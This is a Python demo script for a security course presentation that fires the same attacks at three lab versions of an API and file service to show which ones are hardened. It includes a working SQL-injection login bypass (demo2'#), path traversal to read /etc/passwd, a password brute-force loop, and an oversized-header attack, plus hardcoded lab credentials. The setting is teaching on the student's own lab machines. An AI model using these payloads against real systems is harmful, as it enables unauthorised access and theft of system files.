# Live demo for the CISC 545 presentation: the same attacks against v0, my v1 and the hybrid.
# Stdlib only, run from the laptop. Press Enter between steps.
#   py demo.py            run the demo (host-only IPs)
#   py demo.py --check    pre-flight: are all servers up, can demo2 log in on v1?
#   py demo.py --ts       use the Tailscale IPs instead of host-only
import json, os, socket, sys, time
import urllib.error, urllib.request

TS = "--ts" in sys.argv
API = "100.72.63.41" if TS else "192.168.56.11"
FILES = "100.122.86.85" if TS else "192.168.56.12"
USER, PASSWORD = "demo2", "wonderland"

RED, GREEN, BOLD, END = "\033[91m", "\033[92m", "\033[1m", "\033[0m"
os.system("")  # enables ANSI colors in the Windows console


def post(port, path, body):
    req = urllib.request.Request(f"http://{API}:{port}{path}", data=json.dumps(body).encode("utf-8"),
                                 headers={"Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, json.loads(r.read() or b"{}")
    except urllib.error.HTTPError as e:
        try:
            return e.code, json.loads(e.read() or b"{}")
        except ValueError:
            return e.code, {}


def download(port, token, name):
    """DOWNLOAD over the raw-TCP protocol. Returns (reply, first line of the data)."""
    with socket.create_connection((FILES, port), timeout=5) as s:
        f = s.makefile("rb")
        s.sendall((json.dumps({"type": "DOWNLOAD", "token": token, "filename": name}) + "\n").encode("utf-8"))
        line = f.readline()
        if not line:
            return {"closed": True}, None
        reply = json.loads(line)
        data = f.read(reply["size"]) if reply.get("ok") else None
        return reply, (data.split(b"\n")[0].decode("utf-8", "replace") if data else None)


def long_header(port):
    """A1: 64 KiB header line with no newline."""
    with socket.create_connection((FILES, port), timeout=5) as s:
        s.sendall(b"A" * 65536)
        s.shutdown(socket.SHUT_WR)
        return s.recv(200).decode("utf-8", "replace").strip() or "connection closed"


def show(label, result, bad):
    color = RED if bad else GREEN
    print(f"  {label:<26} {color}{result}{END}")


def step(title):
    input(f"\n{BOLD}[Enter] {title}{END}")


def check():
    ok = True
    for host, port, name in [(API, 8080, "API v0"), (API, 8081, "API v1"), (FILES, 9000, "file v0"),
                             (FILES, 9001, "file v1"), (FILES, 9003, "file hybrid")]:
        try:
            socket.create_connection((host, port), timeout=3).close()
            show(f"{name} {host}:{port}", "up", False)
        except OSError:
            show(f"{name} {host}:{port}", "DOWN (start it, see LAB_SETUP.md)", True)
            ok = False
    if ok:
        code, body = post(8081, "/login", {"username": USER, "password": PASSWORD})
        show("demo2 login on v1", f"{code} {'token ok' if 'token' in body else body}", code != 200)
        if code == 429:
            print("  demo2 or this IP is locked. On vm1: mysql -u cloud -pcloudpass clouddb -e 'DELETE FROM login_attempts_v1;'")
    print("\nReady." if ok else "\nNot ready.")


def demo():
    print(f"{BOLD}Same attacks, three versions. API on {API}, file service on {FILES}{END}")

    step("1. SQL injection on login: username demo2'# with a WRONG password")
    code0, b0 = post(8080, "/login", {"username": "demo2'#", "password": "wrong"})
    code1, b1 = post(8081, "/login", {"username": "demo2'#", "password": "wrong"})
    show("v0 :8080", f"{code0} {b0}", code0 == 200)
    show("my v1 :8081", f"{code1} {b1}", code1 == 200)
    stolen = b0.get("token")

    step("2. Use the stolen token on the file service: DOWNLOAD ../../../etc/passwd")
    if stolen:
        reply, first = download(9000, stolen, "../../../etc/passwd")
        show("v0 :9000", f"{reply} {first or ''}", bool(reply.get("ok")))
    code, body = post(8081, "/login", {"username": USER, "password": PASSWORD})
    real = body.get("token")
    if not real:
        show("v1 login demo2", f"{code} {body} (cannot continue v1 part)", True)
    else:
        for label, port in (("my v1 :9001", 9001), ("hybrid :9003", 9003)):
            reply, first = download(port, real, "../../../etc/passwd")
            show(label + " (real token)", f"{reply}", bool(reply.get("ok")))

    step("3. Brute force: 7 wrong passwords for one username")
    victim = f"victim_{int(time.time())}"
    for port, label in ((8080, "v0 :8080"), (8081, "my v1 :8081")):
        codes = [post(port, "/login", {"username": victim, "password": f"guess{i}"})[0] for i in range(7)]
        show(label, " ".join(map(str, codes)), 429 not in codes)

    step("4. Header attack the AI found (A1): 64 KiB line, no newline")
    for label, port in (("my v1 :9001", 9001), ("hybrid :9003", 9003)):
        try:
            got = long_header(port)
        except OSError as e:
            got = type(e).__name__
        show(label, got, "too long" not in got)

    print(f"\n{BOLD}Done.{END} v0 falls to every attack; v1 blocks them; the hybrid also blocks the AI-found one.")


if __name__ == "__main__":
    check() if "--check" in sys.argv else demo()
